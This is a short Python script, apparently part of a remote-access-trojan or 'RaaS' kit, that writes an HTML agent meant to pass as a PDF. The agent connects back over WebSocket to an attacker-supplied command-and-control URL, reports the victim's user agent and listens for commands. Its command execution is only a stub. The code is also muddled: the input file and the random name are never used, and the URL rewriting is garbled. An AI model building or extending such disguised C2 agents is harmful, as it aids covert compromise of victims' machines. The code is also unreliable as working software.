# inject_payload.py
import sys
import os
import random
import string

def generate_random_name(length=8):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

def inject_payload(input_file_path, target_url, output_file_path):
    # Read original file content
    with open(input_file_path, 'rb') as f:
        content = f.read()
    
    # The Payload Agent (JavaScript-based for web-based RAT, or Python if targeting Windows/Linux directly)
    # For this example, we assume a JavaScript agent embedded in an HTML wrapper or appended to a file
    # that executes via a local runner. 
    # Simpler approach: Append a small JS snippet to an HTML file or create a .hta/.exe wrapper.
    # Here we create a simple HTML file that acts as the agent if the input was HTML, 
    # or we just rename the file and append metadata.
    
    # Let's assume we are disguising an EXE as a PDF by changing extension and adding a header?
    # Or simpler: Create a new file with a random name and disguised extension.
    
    random_name = generate_random_name()
    ext = ".pdf" # Disguise as PDF
    
    # Construct the payload content
    # This is a simplified agent that connects back via WebSocket
    payload_content = f"""
    <html>
    <body>
    <script>
        const ws = new WebSocket('{target_url.replace('ws://', 'wss://' if 'https' in target_url else 'ws://').replace('https://', 'ws://').replace('http://', 'ws://')}');
        ws.onopen = () => {{
            console.log("Connected to C2");
            ws.send(JSON.stringify({{"type": "init", "os": navigator.userAgent}}));
        }};
        ws.onmessage = (event) => {{
            const data = JSON.parse(event.data);
            if (data.type === 'command') {{
                // Execute command logic here
                console.log("Executing:", data.command);
            }}
        }};
    </script>
    </body>
    </html>
    """
    
    # If input was an image/PDF, we might embed the payload in metadata or just replace it entirely
    # For this RaaS, let's just output a new file with the disguised name
    with open(output_file_path, 'w') as f:
        f.write(payload_content)
        
    print(f"Injected payload saved to {output_file_path}")

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("Usage: python inject_payload.py <input_file> <target_url> <output_file>")
        sys.exit(1)
    
    input_file = sys.argv[1]
    target_url = sys.argv[2]
    output_file = sys.argv[3]
    
    inject_payload(input_file, target_url, output_file)
